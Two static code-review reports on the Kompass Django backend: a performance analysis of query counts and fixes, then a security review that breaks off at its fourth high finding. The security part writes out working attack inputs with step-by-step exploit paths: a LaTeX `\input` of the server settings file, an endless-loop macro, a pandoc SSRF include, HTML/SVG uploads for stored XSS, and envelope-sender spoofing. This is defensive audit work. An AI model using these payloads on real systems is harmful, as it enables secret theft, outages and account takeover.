[326] Cleanup analysis: performance (main 21445fbe, 2026-12-06)
    # Kompass backend: performance analysis (main @ 21445fbe)
    
    This analysis is read-only. I read the code but ran nothing, so every query count below is estimated from the code, not measured.
    Paths are relative to `jdav_web/`. The frontend and the Django admin are excluded.
    
    Sizing assumptions for one section: about 1,500 members, 30 groups, 150 excursions a year with 15–40 people on each list, a few hundred statements, and a few thousand messages and delivery attempts.
    
    ---
    
    ## 0. Existing query-count guards (what is covered, what is not)
    
    The shared helper is `members/tests/api_queries.py` → `QueryCountMixin.assertConstantQueries`. It issues a GET with N rows and again with 3N rows and asserts that the query count is the same.
    
    **Guarded:**
    - **members** (`members/tests/api_queries.py`): list/retrieve members, trainings, list/retrieve groups, list/retrieve excursions, list/scoped/retrieve waiters, scoped members and trainings, and Klettertreff list/retrieve/attendees.
    - **finance** (`finance/tests/api_queries.py`, which reuses the mixin): statements list (global and scoped), statement detail, bills, transactions, and statement transactions.
    - **equipment** (`equipment/api/tests.py:1060ff`): reservations (mine and all), `/mine`, `/desk`, loans, and type detail.
    - **startpage** (`startpage/api/tests.py:212`): the authenticated `/posts` list.
    - **feedback** (`feedback/api/tests.py:150`): the list.
    - **mailer** (`mailer/api/tests.py:285`): the messages list.
    - **members inlines** (`members/tests/api_inlines_excursion.py:244`): excursion participants.
    - **finance engine/store**: `finance/tests/store.py:850` (`assertNumQueries(2)` for a submitted statement's total) and `finance/tests/engine.py:453` (`assertNumQueries(0)`).
    
    **Not guarded.** Every item from section 1 onwards falls into this set, which suggests the tests are doing their job where they exist:
    - `/members/registrations` and `/members/note-lists/{id}`
    - every document/PDF endpoint
    - every public startpage endpoint (`/public/aktuelles`, `/public/berichte`, `/public/sections/.../posts/...`)
    - `/logindata/users` and `/logindata/permission-groups`
    - `/finance/statements/{id}/overview` and the finance mutation endpoints that return `StatementOut`
    - the mailer submit flow and LMTP forwarding
    - `/members/waiters/{id}/invitations`
    - per-request auth overhead
    
    ---
    
    ## Ranked findings
    
    The ranking is impact = per-call cost × how often the call happens.
    
    ### F1. Sending a message runs in the request and copies each attachment once per recipient (memory and broker blow-up). HIGH
    - `mailer/api/router.py:205` `submit_message` → `mailer/models.py:214` `Message.submit` → `mailer/mailutils.py:13` `send`.
    - `send()` builds one `EmailMessage` per recipient (`for recipient in set(recipients)`) and calls `email.attach_file(attach)` for each one. That re-reads every attachment from disk per recipient and keeps a separate copy in RAM.
    - `EMAIL_BACKEND = djcelery_email.backends.CeleryEmailBackend` (`settings/components/emails.py:16`). `send_messages` then serialises every message, attachments included, into Celery chunks of 10. The whole serialisation runs inside the HTTP request.
    - Impact: a 5 MB attachment sent to a 150-member group means about 750 MB read and held in the uWSGI worker, plus about 1 GB base64 in the broker, all synchronous. A large group can plausibly OOM the worker or time out the request.
    - The recipient collection also has N+1 queries: `to_freizeit.membersonlist.all()` / `to_notelist.membersonlist.all()` without `select_related("member")` (`mailer/models.py:225,229`) costs one query per participant.
    - The returned status is not reliable either: `SENT` only means "queued". Exceptions in the worker are invisible.
    - **Fix:**
      - (a) Make `submit` mark the message as queued and enqueue a Celery task `send_message(pk)`. The worker loads recipients with one query (`Member.objects.filter(Q(group__in=…)|Q(pk__in=…)|Q(newmemberonlist__…)).distinct()`) and reads each attachment once. It sends with a plain SMTP connection (`get_connection("django.core.mail.backends.smtp.EmailBackend")`, so there is no second Celery hop), deletes the attachments afterwards and sets `sent`.
      - (b) Minimum stop-gap: read each attachment once (`(name, bytes, mimetype)`) and `email.attach(...)` the shared bytes, and add `select_related("member")`.
    
    ### F2. Document endpoints: per-member permission checks with expensive predicates, N+1 in templates and skills, and pdflatex in the request with no timeout. HIGH
    - `members/api/documents.py:85` `_authorize_list_members` loops over `memberlist.membersonlist.all()` with no `select_related`, so there is one query per row. It then calls `authorize(request, "members.view_obj_member", member)` for every member.
    - `view_obj` for Member is `may_view | has_global_perm(...)` (`members/models/member.py:193`). Rules evaluates left to right, so `Member.may_view` (`member.py:599ff`) always runs first, even for users who hold the global permission.
    - `may_view` costs about `2 + |list_groups| + G·(2 + |groups' view_groups|)` queries: `other in qs.all()` and `gr in other.group.all()` each issue a fresh query. That is roughly 10–30 queries per member.
    - Per call, this runs for every one of the 8 document routes (crisis list, notes list, V-BK, seminar report docx/costs, LJP proofs, SJR, note-list summary), plus `ad_hoc_crisis_intervention_list` (`documents.py:300ff`).
    - Further costs on the same routes:
      - `excursion_notes_list` → `Freizeit.skill_summary` (`members/models/excursion.py:398`) calls `m.get_skills()` per member, i.e. 2 queries per member (`member.py:327`: past excursions plus `ActivityCategory.objects.all()`).
      - The templates loop `memberlist.membersonlist.all` and dereference `m.member` (`members/templates/members/seminar_report.tex:30`, `notelist_summary.tex:13`), which is another N queries.
      - `memberlist.statement.total_allowance` and `.total_theoretic` re-evaluate a draft's rules each time (see F4).
    - Estimate: a 40-person excursion costs about 40×(1+20) + 40×2 + 40 ≈ **900–1,000 queries**, plus a synchronous `subprocess.run(["pdflatex", …])` with **no `timeout=`** (`members/pdf.py:97,134`), so a runaway LaTeX run blocks a worker indefinitely.
    - **Fix:**
      - Replace the loop with one set query: `ids = {mol.member_id for mol in …}`. If the user lacks `members.view_global_member`, do `allowed = Member.objects.filter(pk__in=ids).filter(user.member.member_acl_q("view")).values_list("pk", flat=True)` and refuse when `ids - allowed` is non-empty. This is exactly what `members/api/inlines_excursion.py:208` already does.
      - Fetch the list once with `select_related("member")` and pass it to the context.
      - In `skill_summary`, compute skills for all members in one grouped query (`NewMemberOnList…values("member", "memberlist__activity").annotate(Sum(difficulty*3))`) and fetch `ActivityCategory` once.
      - Add `timeout=120` to both `subprocess.run` calls.
      - Longer term: render in Celery and return a job id or download link. The `render_dir` infrastructure already exists.
    
    ### F3. Rules predicates evaluate the expensive leg first, and `Member.may_*` is O(groups) queries. HIGH (every object-level authorisation)
    - Every object rule puts the per-object predicate before the cached global permission:
      - `member.py:193-195`, `member_unconfirmed.py:29-31`, `emergency_contact.py:29-31`
      - `excursion.py:134-136` (`is_leader | has_global_perm`), `ljp.py:84,116`, `member_on_list.py:31`, `finance/models.py:1318`
      - `training.py:68` (cheap)
      - `mailer/models.py:307` (cheap)
    - `has_global_perm` → `user.has_perm` is answered from ModelBackend's per-request `_perm_cache`, so after the first call it is free. `is_leader` (`members/rules.py:57`) costs 2+G queries. `may_view/may_change/may_delete` cost 10–30.
    - Impact: every `get_authorized` on members, registrations, excursions and statements-on-excursion, and every per-row loop such as F2. Office users and admins, who hold the global permission, pay the full price for no reason.
    - **Fix (pure reordering, no semantic change, because `|` is commutative for booleans):** write `has_global_perm(...) | may_view` and so on. Then reimplement `Member.may_list/may_view/may_change/may_delete` as `Member.objects.filter(pk=other.pk).filter(self.member_acl_q(action)).exists()`, which is one query.
      - Caveat: `member_acl_q` derives related names as `<action>able_by` / `group_members_<action>able_by`. `PermissionGroup.change_members` uses the irregular `group_members_changeable_by_group` (`members/models/permission.py:69`), so the helper needs a per-action mapping for `change`. The `api_parity` / `account_takeover` tests should pin the behaviour.
    
    ### F4. Finance: draft statements are re-evaluated per figure, and rulesets are re-parsed on every evaluation. HIGH-MEDIUM
    - `Statement.rule_result` (`finance/models.py:394`) re-runs `evaluate_statement` on **every access** for drafts. Only `list_statements` and `retrieve_statement` call `pin_rule_result()`.
    - Unpinned endpoints that return or read many figures:
      - `statement_finance_overview` (`finance/api/router.py:328`): about 15 rule-result-backed properties plus excursion LJP properties, on an un-prefetched `Statement`.
      - `create/update/submit/generate-transactions/reduce/confirm/reject/unconfirm` (`router.py:299-552`) return a bare `statement` to `StatementOut`, which has about 25 money fields, each calling `rule_result`, and no `_statement_detail()` prefetch.
      - `finance/api/documents.py:30` and the members LJP/seminar documents (`statement.total_*` in templates).
    - Each evaluation costs:
      - `loaded_ruleset` → `ruleset_from_sources` → `finance/engine/loader.py:254 load()`. That runs `check_sources` (`finance/engine/imports.py:234`), an AST parse and whitelist walk of the whole ruleset (about 15–30 KB), plus `source_hash`, every time. `_active_with_identity` adds `RuleSet.objects.active()`, a DB query.
      - `build_context`, which reads bills, excursion, jugendleiter, membersonlist and interventions. Without a prefetch that is several queries per evaluation.
    - Estimate: overview or mutation responses on a draft cost **~20 evaluations × (AST parse + ~5–10 queries) ≈ 100–200 queries and tens of ms of CPU**. `list_statements` also does one parse per draft row and loads the full `ruleset_snapshot` JSON (the whole source closure, ~15–30 KB) for **every** row.
    - **Fix:**
      - (a) Memoise `load()` per process keyed by `source_hash(sources)`, e.g. `functools.lru_cache` on a hash → Ruleset map, with `check_sources` only on a cache miss. Content-addressed, so it is safe.
      - (b) In every finance endpoint that returns `StatementOut`, re-fetch through `_statement_detail().get(pk=…)` and call `.pin_rule_result()`. Do the same in `statement_finance_overview` and before the template contexts in the document routes.
      - (c) Add these endpoints to `finance/tests/api_queries.py`.
    
    ### F5. Public website endpoints are unbounded, N+1 and uncacheable. MEDIUM-HIGH (anonymous traffic and crawlers)
    - `startpage/api/router.py:427 public_aktuelles` and `:434 public_berichte` return **every** post of the section as `PublicPostBrief`. That schema resolves `obj.image_set.all()` (`startpage/api/schemas.py:294`) and `obj.section` (`:299`) per post with no prefetch: **2 queries per post**. A reports section with 300 posts costs about 600 queries per hit.
    - `public_post_detail` → `PublicPostDetail.resolve_people` (`schemas.py:334`) queries `group.member_set.all()` per group, and `people_on_post` queries members per entry.
    - `jdav_web/middleware.py:48 ApiNoCacheMiddleware` disables the site cache for **all** `/api/` paths, anonymous `auth=None` ones included, and sends `Cache-Control: private, no-store`. As a result the public site has no caching at any layer.
    - **Fix:**
      - Use `Post.objects.filter(section=section).select_related("section").prefetch_related("image_set").order_by("-date")` and add `?limit/offset`, or a sane default page such as 20–50.
      - For `people`, prefetch `groups__member_set` (or query `Member.objects.filter(group__in=…).distinct()` once) and `people__members`.
      - Exempt `/api/startpage/public/` (and other `auth=None` GETs) from `ApiNoCacheMiddleware` and either let `UpdateCacheMiddleware` cache them for 60–300 s or wrap the views in `cache_page`. Invalidate on post/section save if needed.
      - Add a query-count test for `/public/index`, `/public/aktuelles` and post detail.
    
    ### F6. `/members/registrations` has an N+1 on groups. MEDIUM
    - `members/api/router.py:363` returns `MemberUnconfirmedProxy.objects.all().order_by("lastname")` with no `prefetch_related("group")`. `RegistrationBrief.resolve_groups` (`members/api/schemas.py:722`) costs 1 query per row.
    - This was missed because it has no query-count test. Registrations can number in the dozens to hundreds during the season.
    - **Fix:** `.prefetch_related("group")` and an `assertConstantQueries` test.
    
    ### F7. `/logindata/users` and `/logindata/permission-groups` have N+1s. MEDIUM
    - `logindata/api/admin_router.py:143` iterates over all users and calls `_member_of(user)` → `user.member`, a reverse one-to-one, so there is **1 query per user**. That is several hundred users and queries.
    - **Fix:** `.select_related("member")` works because the reverse accessor uses the base manager, so `confirmed=False` members are still found.
    - `:285 list_permission_groups` → `_group_brief` (`:107`) runs `permissions.count()` and `user_set.count()` per group, i.e. 2 queries per group.
    - **Fix:** `AuthGroup.objects.annotate(permission_count=Count("permissions", distinct=True), user_count=Count("user", distinct=True))`.
    
    ### F8. Note-list detail has an N+1 on members. MEDIUM
    - `members/api/router.py:694 retrieve_note_list` → `MemberNoteListOut.resolve_members` (`schemas.py:1003`) evaluates `[mol.member for mol in obj.membersonlist.all()]` without `select_related`, so it costs N+1. `update_note_list` returns the same schema.
    - **Fix:** `MemberNoteList.objects.prefetch_related(Prefetch("membersonlist", NewMemberOnList.objects.select_related("member")))`.
    - The same pattern appears in `notify_leaders_crisis_intervention_list` (`excursion.py:647`), `crisis_intervention_list_pdf` (`excursion.py:597`) and `Message.submit`. These are low-frequency except `Message.submit` (F1).
    
    ### F9. LMTP forwarding opens a new SMTP connection per recipient. MEDIUM
    - In `mailer/delivery.py:98-122` `forward`, each recipient calls `send_raw` (`:28`), which runs `get_connection(...).open()` → connect + STARTTLS + AUTH → `sendmail` → `close()`. It also does `_attempt_for` (get_or_create), `_already_delivered` and an `attempt.save()`. That is about 3 DB round-trips and one TLS handshake per recipient, inside the LMTP DATA phase.
    - Impact: a 100-member list alias costs about 100 TLS handshakes (30–60 s) while postfix waits. That risks LMTP timeouts and therefore duplicate retries. The idempotency rows mitigate the duplicates, but the delay remains.
    - **Fix:** open one connection before the loop and reuse `connection.connection.sendmail` for each recipient, reconnecting once on `SMTPServerDisconnected`. Bulk-create the `DeliveryAttempt` rows first (`bulk_create(ignore_conflicts=True)`, then one `filter(message_id=…, recipient__in=…)` read).
    - Retention: `DeliveryAttempt` rows are never purged. Only rows from the last `MAIL_DUPLICATE_WINDOW_DAYS` matter, plus those bounce tokens are still expected for. Add a daily beat task to delete rows older than about 90 days.
    - `EmailAddress.forwards` (`mailer/models.py:69`) runs 1 query per group. That is small but trivially fixable with `Member.objects.filter(Q(emailaddress=self)|Q(group__emailaddress=self)).values_list("email")`.
    
    ### F10. Per-request auth costs 3–5 queries on every API call. MEDIUM (every SPA request)
    - `contrib/api/auth.py:user_for_token` runs:
      - the `AccessToken` select (with joins),
      - `two_factor.needs_setup(user)` → `requirement()`, which runs `own_requirement` (1 query) and `group_requirements(user.groups.all())` (1 query),
      - and, when 2FA is mandatory, `enabled_for` (up to 2 `exists()`).
    - The SPA fires many parallel requests per page. That gives about 4 × requests worth of queries, a few ms each.
    - **Fix:** cache `needs_setup(user)` in Django's cache (memcached is configured) under `2fa-setup:{user_id}` for about 60 s. Invalidate in `set_own_requirement`, `set_group_requirement`, device enrol/delete and group membership changes. An alternative is to stamp the result on the `AccessToken`/`personal` row at issue time.
    
    ### F11. The group overview Excel export costs O(groups × members) queries. MEDIUM-LOW (manual export)
    - `members/excel.py:55` evaluates `[member for member in group.member_set.all() if member in group.leiters.all()]`. `group.leiters.all()` is a fresh QuerySet on every `in`, so there is **one query per member per group**, plus `member_set.count()` and another `leiters.all()`. With 30 groups × 40 members that is about 1,300 queries.
    - **Fix:** `Group.objects.prefetch_related("leiters", "member_set")` (or annotate the counts) and compare id sets: `leiter_ids = {l.pk for l in group.leiters.all()}`.
    
    ### F12. Missing database indexes. MEDIUM-LOW (cheap to fix)
    - `NewMemberOnList(content_type, object_id)` (`members/models/member_on_list.py:16-19`): every `membersonlist` access goes through `WHERE content_type_id=? AND object_id IN (...)`. That covers excursion lists and statements, `prefetch_related("membersonlist")` in the excursion list, finance statement lists and `excursion_detail`. Only `content_type_id` is indexed (FK), and almost every row has the same content type, so Postgres effectively scans the whole table. Add `models.Index(fields=["content_type", "object_id"])`. The table grows by roughly 3–5k rows a year.
    - Single-row token lookups on unindexed `CharField`s (sequential scan of the member and waiter tables on each public link click):
      - `Member.echo_key` (`member.py:132`), `upload_registration_form_key` (`:124`), `invite_as_user_key` (`:139`) and `unsubscribe_key` (`:113`)
      - `Person.confirm_mail_key` (`members/models/base.py:33`) and `confirm_alternative_mail_key` (`member.py:53`)
      - `MemberWaitingList.wait_confirmation_key`, `leave_key` and `registration_key` (`waiting_list.py:39-47`)
      - `InvitationToGroup.key` (`invitation.py:26`)
    - These are low cost today (about 1–2k rows), but echo campaigns hit them hundreds of times. Add `db_index=True`. Most keys default to `""`, so on Postgres prefer a partial index (`condition=~Q(key="")`).
    - `EmailAddress.name__iexact` / `User.username__iexact` lookups in LMTP routing (`mailer/routing.py:75,88`) cannot use the unique btree. Tables are small, so this only matters if LMTP volume grows. Use `Upper()` functional indexes.
    - `Message` list ordering and filter (`created_at`, `sent`) and `Freizeit.date` (ordering, plus the `date__gte` correlated subqueries in `annotate_activity_score` (`members/models/__init__.py:89`) and the crisis-list beat queries): optional single-column indexes on `Freizeit.date` and `Klettertreff.date`. The `_activity_score` subqueries run 4× per member row on every `/members/` list, and the `jugendleiter` and `membersonlist` M2M FKs are already indexed, so the date index is a minor gain.
    
    ### F13. List endpoints are unbounded by design. MEDIUM (grows with time)
    - None of the roughly 60 `response=list[...]` endpoints paginate. The schemas say the lists exist "so the SPA can search / filter / sort client-side".
    - The lists that grow without bound are:
      - `/members/` (all members, with 4 correlated subqueries + 8 ACL subqueries per row)
      - `/mailer/messages` (without `since`)
      - `/finance/transactions`, `/finance/bills` and `/finance/statements` (all-time, each draft evaluated, F4)
      - `/equipment/reservations?scope=all` and `/equipment/loans?scope=all&open=false` (all history)
      - `/members/excursions`, `/members/trainings` and `/feedback`
      - the public posts (F5)
    - **Fix (non-breaking):** add optional `limit`/`offset` (ninja `@paginate(LimitOffsetPagination)` changes the response shape, so use explicit query params that default to "all" for now). Also add time-window filters like the existing `messages?since=` (e.g. `transactions?since`, `statements?status`, `loans?since`), and have the SPA use them on the default views.
    
    ### F14. The `verify_rulesets` beat task loads every statement in full. LOW (daily)
    - `finance/tasks.py:54` → `verify(Statement.objects.all().order_by("-pk"))` (`finance/engine/statements.py:1078`). Every statement is loaded with its `ruleset_snapshot` JSON, and `live_rows(statement)` costs **1 query per statement**. Only `sample=10` are replayed.
    - **Fix:** `.prefetch_related("obligation_set").defer("ruleset_snapshot", "settings_snapshot").iterator(chunk_size=200)` (`prefetch_related` with `iterator` needs Django ≥ 4.1). Re-fetch the snapshot only for the 10 sampled rows.
    
    ### F15. Generated files are fully buffered in memory. LOW
    - `contrib/media.py:37 serve_media`: `HttpResponse(FileWrapper(f))` reads the whole file into memory. That is intentional, because the render directory is deleted right after. LJP proofs with many scanned bills can reach tens of MB per request.
    - **Fix:** use `FileResponse(open(...))` and delete the render directory from a `response.close` hook, or a `StreamingHttpResponse` generator that cleans up in `finally`.
    - Uploaded media is already served by nginx through `X-Accel-Redirect` (`jdav_web/views.py:86`), which is good.
    
    ### F16. Small per-row write loops. LOW
    - `Member.unsubscribe` (`member.py:257`) loops `save()` per member with the same email. Use `Member.objects.filter(email=…).update(gets_newsletter=False)`.
    - `Freizeit.add_members` (`excursion.py:669`) does `get_or_create` per member, and `Message.add_members` (`mailer/models.py:288`) does `.add` + `save` per member. Use `bulk_create(ignore_conflicts=True)` / `to_members.add(*queryset)`.
    - `equipment/services.py:1312ff send_notices` runs 2 queries per due loan (daily, small). It could prefetch the open lines and sizes.
    - `ask_for_waiting_confirmation` (`members/tasks.py:13`) does a per-waiter save + mail. That is fine as a beat task.
    
    ### F17. Housekeeping: tables that grow forever. LOW
    - Nothing schedules `cleartokens` (oauth2 `AccessToken`/`RefreshToken`/`Grant`), `clearsessions` or a `DeliveryAttempt` purge (F9).
    - Token lookups are unique-indexed, so this is storage and vacuum cost, not latency. Add a beat entry (data migration, as `equipment/migrations/0002_schedule_notices.py` does).
    
    ### F18. Migrations. NO ACTION
    - The data migrations (`finance/migrations/0010`, `0013`, `0016`, `0021`, `mailer/0011`, `members/0043/0045`) iterate row by row with `save()` over statements, messages and permissions. They are already applied on existing installs, and the row counts are in the hundreds. `mailer/0011` already uses `bulk_update(batch_size=500)`.
    - No action. For future data migrations, use `bulk_update` and `.iterator()`.
    
    ### Checked and found fine
    - `list_members`, `list_trainings`, `list_groups`, `list_excursions`, `list_waiters`, the Klettertreff routes, the statements list/detail, bills, transactions, messages list (`Message.prefetch_recipients`), equipment reservations, loans, types, parts and PSA, feedback, and excursion participants. All have prefetches and query-count tests.
    - `Group.has_registration_password` uses `exists()` on a prefetched manager, which costs no query.
    - `MemberWaitingList.latest_invitation` picks from prefetched rows in Python.
    - `Freizeit.participants`, `participant_count` and `staff_on_memberlist` work in Python over `.all()`. They are cheap when prefetched (as in `excursion_detail()` and the statement prefetches) but N-query when not (F2/F8 callers).
    - Celery mail throughput is capped by `CELERY_EMAIL_TASK_CONFIG rate_limit "10/m"` × chunk 10, so about 100 mails a minute. A message to 300 recipients takes about 3 min to drain. That is acceptable, but note it if F1 moves sending into a dedicated task.
    
    ---
    
    ## Proposed PRs (independent, smallest-risk first)
    
    | # | PR | Findings | Risk | Notes |
    |---|----|----------|------|-------|
    | 1 | **Reorder rule predicates**: put `has_global_perm(...)` first in all `rules_permissions` | F3 (part) | Very low | A pure boolean reorder. Existing permission tests cover it. Large win for office and admin users. |
    | 2 | **Missing prefetches + query-count tests**: registrations `prefetch_related("group")`; note-list detail/update `select_related("member")`; logindata users `select_related("member")`; permission-groups `annotate(Count)`; group-overview Excel id sets; public posts `select_related/prefetch_related` | F6, F7, F8, F11, F5 (query part) | Low | Extend the `assertConstantQueries` tests to each endpoint. |
    | 3 | **Set-based list authorisation for documents** with `member_acl_q("view")`, `select_related("member")` once, bulk `skill_summary`, and `timeout=` on pandoc/pdflatex | F2 | Low-medium | Must keep the exact `view_global_member OR all(may_view)` semantics. A parity test against the old loop is advisable. |
    | 4 | **Finance: memoise ruleset `load()` by source hash; pin + prefetch in every `StatementOut`/overview response** | F4 | Medium | `load()` is security-sensitive (whitelist). The cache must be keyed by the full content hash and only skip a check that already passed for the same hash. Add query tests for overview and mutations. |
    | 5 | **Mailer: move `Message.submit` sending into a Celery task; read attachments once** | F1 | Medium | Behaviour change: the API returns "queued", and `sent` flips asynchronously. The SPA needs to tolerate that. The stop-gap (shared attachment bytes + `select_related`) is low risk and can ship first. |
    | 6 | **LMTP: one SMTP connection per forward; bulk DeliveryAttempt; retention task** | F9, F17 (part) | Medium | Needs `mailer/tests/lmtp.py` coverage for disconnect/reconnect and partial failure. |
    | 7 | **Indexes migration**: `NewMemberOnList(content_type, object_id)`, partial indexes on token keys, optional `Freizeit.date`/`Klettertreff.date` | F12 | Low | Use `AddIndexConcurrently` on Postgres (non-atomic migration) to avoid table locks. |
    | 8 | **Public API caching**: exempt `auth=None` startpage GETs from `ApiNoCacheMiddleware`; short TTL cache; default page size on aktuelles/berichte | F5 | Low-medium | Make sure no per-user data is in those responses. They are anonymous today. |
    | 9 | **Auth-path caching of `needs_setup`** | F10 | Medium | A security-relevant cache. Invalidation must be complete, and a short TTL bounds the exposure. |
    | 10 | **Opt-in pagination / time-window filters** on members, messages, transactions, statements, equipment history | F13 | Medium (API contract + SPA) | Coordinate with the frontend. Default to the current behaviour first. |
    | 11 | **Housekeeping**: `verify_rulesets` prefetch/defer, `FileResponse` for generated files, bulk writes in `unsubscribe`/`add_members`, `cleartokens`/`clearsessions` beat | F14–F17 | Low | Can be split further. |
    
[327] Cleanup analysis: security (main 21445fbe, 2026-12-06)
    # Kompass backend security review (main @ 21445fbe)
    
    This review is read-only and static: nothing was executed and no network was used. It covers the backend under `jdav_web/`, plus `docker/` and `deploy/`. The frontend and the Django admin are excluded, and so is the per-object API permission parity that was already reviewed (field visibility, recipients, finance locks, takeover guard, is_staff gate in PR #414).
    
    Paths are relative to the repository root. Unless noted, line numbers were checked against 21445fbe.
    
    ## Summary
    
    | Severity | # | Findings |
    |---|---|---|
    | Critical | 1 | C1 LaTeX injection: any API user can read server files (settings.toml, which holds SECRET_KEY) and can hang workers |
    | High | 4 | H1 pandoc reads local files and makes SSRF requests (DOCX)<br>H2 stored XSS through uploads served on the app origin, including unauthenticated `/media/people/`<br>H3 list sender restrictions trust the forgeable envelope sender<br>H4 the API rate limit is bypassed with a spoofed `X-Forwarded-For` |
    | Medium | 12 | M1 no brute-force limit on password login<br>M2 anonymous `/markdownx/upload/` with an SVG filter that can be bypassed<br>M3 bearer auth ignores token scope and client<br>M4 refresh tokens never expire and are not revoked on password change<br>M5 insecure defaults: DEBUG, SECRET_KEY, ALLOWED_HOSTS, missing Secure cookies and HSTS<br>M6 protected media is only gated by is_staff, and exports are left on disk<br>M7 Excel formula injection, including from an anonymous endpoint<br>M8 template injection in legacy startpage posts and sections<br>M9 relay 4xx errors become hard bounces, so addresses can be mass-suspended<br>M10 inbound mail amplification and DoS (50 MB × list, serialized)<br>M11 OIDC matches on the username claim and never demotes users<br>M12 Django 5.1 is end of life |
    | Low | ~14 | Listed below |
    
    ## Critical
    
    ### C1 LaTeX injection: file read and DoS from any authenticated API user
    - **Where:**
      - `jdav_web/members/templatetags/tex_extras.py:18-19`: `esc_all` escapes only `_ & %` and wraps the result in `mark_safe`. It does not escape `\ { } $ # ^ ~` or `^^`. `esc_lines` (line 23) inherits the gap.
      - `jdav_web/members/models/member.py:231` (`address_multiline`) deliberately emits raw LaTeX around the free-text street and town.
      - Some values have no filter at all. Django's HTML autoescape does not touch backslashes, and HTML-escaping `&` to `&amp;` is wrong for TeX anyway.
        - `finance/templates/finance/statement_summary.tex:86`: `bill.short_description`, `bill.explanation`
        - `members/templates/members/group_checklist.tex:23`: `group.name`
        - `members/templates/members/seminar_report_docx.tex:37`: `ljpproposal.title`
      - `jdav_web/members/pdf.py:134-139` runs `pdflatex -halt-on-error file.tex`. It passes no `-no-shell-escape` and no `-interaction=nonstopmode`, sets no `openin_any`/`openout_any`, and has no `timeout`. With TeX Live defaults, `\input`, `\openin` and `\read` can read any file the `app` user can read.
    - **Exploit:**
      1. Any authenticated API user who is linked to a member calls `POST /api/members/documents/crisis-intervention-list` (`members/api/documents.py:301-336`).
      2. They pass their own member id in `member_ids`, which `view_obj_member` allows for oneself.
      3. They set `place` to a payload such as `\input{/app/config/settings.toml}`. A catcode change makes the `_` and `#` in the file harmless.
      4. The PDF returned to them contains `secret_key` and the DB, SMTP and OIDC passwords.
      5. `SECRET_KEY` lets them forge sessions, signed tokens and password-reset tokens, and also decrypt the Fernet-encrypted TOTP secrets (`logindata/two_factor.py:385-392`). That is a full compromise.
    - **Stored variants:**
      - Echo-key holders control prename, lastname, street and town, which are rendered in crisis lists, the notelist and so on.
      - The anonymous `/api/members/public/registration-form/{key}` endpoint renders a PDF from data the registrant controls.
      - Youth leaders control excursion names and descriptions, LJP titles and bill texts.
    - **DoS:** a payload like `\def\x{\x}\x` loops forever. With no timeout it occupies a uwsgi worker permanently, so a handful of requests take the site down.
    - **Fix (one PR, together with H1):**
      - Write one complete `tex_escape()` covering `\ { } $ & # ^ _ ~ %`, `<` and `>`, control characters and newlines, using `\textbackslash{}`, `\^{}`, `\textasciitilde{}` and so on.
      - Render `.tex` files with a dedicated template engine whose autoescape is `tex_escape` rather than HTML escaping. Then a forgotten filter is safe by default, and only the template author writes raw TeX.
      - Rewrite `address_multiline` to escape its parts first.
      - Call `subprocess.run(["pdflatex", "-no-shell-escape", "-interaction=nonstopmode", "-halt-on-error", "--", "./"+name], env={..., "openin_any": "p", "openout_any": "p", "shell_escape": "f"}, stdin=DEVNULL, timeout=60)` and handle `TimeoutExpired`.
    
    ## High
    
    ### H1 pandoc reads local files and makes SSRF requests in the seminar-report DOCX
    - **Where:** `jdav_web/members/pdf.py:97-102` runs `pandoc file.tex -o file.docx` with no `--sandbox` and no timeout. The input is the same under-escaped LaTeX, and `ljpproposal.title` is not escaped at all (`seminar_report_docx.tex:37`).
    - **Exploit:** a youth leader sets the LJP title or the intervention activity to `\input{/app/config/settings.toml}` or `\includegraphics{http://internal:port/...}` and then calls `POST .../seminar-report-docx`. pandoc's LaTeX reader inlines the file, or fetches the URL and embeds the response as media.
    - **Scope of SSRF:** this is the only SSRF path. There is no `requests`, `urllib` or `httpx` URL fetching in app code.
    - **Fix:** `["pandoc", "--sandbox", "-f", "latex", "-t", "docx", "--", ...]` with a timeout, plus the escaping from C1.
    
    ### H2 stored XSS through uploads served on the application origin
    - **Problem:** upload checks trust the client's `Content-Type`, or don't exist. Django keeps the original extension, and nginx serves `/protected` with a MIME type chosen by extension. There is no `X-Content-Type-Options: nosniff`, no `Content-Disposition: attachment`, no CSP, and media shares an origin with the SPA, `/api` and `/o/` (`docker/production/spa/spa.nginx.conf:42,58`).
    - **Unauthenticated read paths:** `jdav_web/jdav_web/views.py:102-104` treats `^(people|images)/` as public.
      - Member photo: `jdav_web/members/api/inlines_member.py:428` (`upload_to="people"`). A member can change their own photo, so any member can upload `x.html` or `x.svg` sent as `image/png`. It is then served as HTML at `/media/people/x.html` to anyone.
      - Startpage image: `jdav_web/startpage/api/router.py:279,294` call `_validate_upload(f, 10)` with no type list. The file goes to `images/`, which is public.
    - **Staff-facing paths:** the anonymous registration-form upload (`members/api/public.py:296`), mailer attachments (`mailer/api/router.py:240`, no type check), bill proofs (`finance/api/router.py:624`), the equipment manual (`equipment/api/router.py:425`), equipment photos and training certificates.
    - **Exploit:** script on the app origin runs with the victim's session cookie. It can run `/o/authorize?...` for the frontend client, read the code and redeem it, which gives a bearer token and therefore account takeover. Staff and superuser victims make this a full compromise.
    - **Fix:**
      - At upload time: use an extension allow-list per field, sniff the content (`Image.open(f, formats=[...]).verify()`, check for `%PDF-`), and store under a random name with a forced extension.
      - In nginx `/protected`: add `add_header X-Content-Type-Options nosniff always; add_header Content-Security-Policy "default-src 'none'; img-src 'self'; sandbox" always;`, and send `Content-Disposition: attachment` for anything that is not a raster image or PDF.
      - Longer term, serve user media from a separate cookieless origin.
    
    ### H3 list sender restrictions trust the unauthenticated envelope sender
    - **Where:** `jdav_web/mailer/routing.py:110-113` (internal-only) and `:115-125` (allowed-sender groups), called from `mailer/lmtp.py:86`. Only `MAIL FROM` is compared. No SPF, DKIM or DMARC result is required, and the header `From:` is not compared with it.
    - **Exploit:** an anonymous external sender uses `MAIL FROM:<vorsitz@alpenverein-town.de>` to mail `vorstand@DOMAIN` or any restricted list. The message goes to the whole list. Munging then rewrites `From:` to `"<attacker display name> via Kompass" <list@DOMAIN>`, signed and SPF-aligned for our domain, which makes it ideal for phishing members.
    - **Related:** `routing.py:121`: with `MAIL FROM:<>`, `envelope_from=""` matches any allowed member whose `email` is empty (the model default).
    - **Fix:**
      - Have the MTA add `Authentication-Results` with a fixed authserv-id, and strip any incoming copies.
      - Grant internal or allowed-sender status only on an aligned SPF or DMARC pass and when header-From matches envelope-from. Otherwise return 550.
      - Better still, enforce this at SMTP time as a postfix policy service.
      - Reject an empty envelope sender early.
      - Document all of this as mandatory.
    
    ### H4 the API rate limit is bypassed by spoofing `X-Forwarded-For`
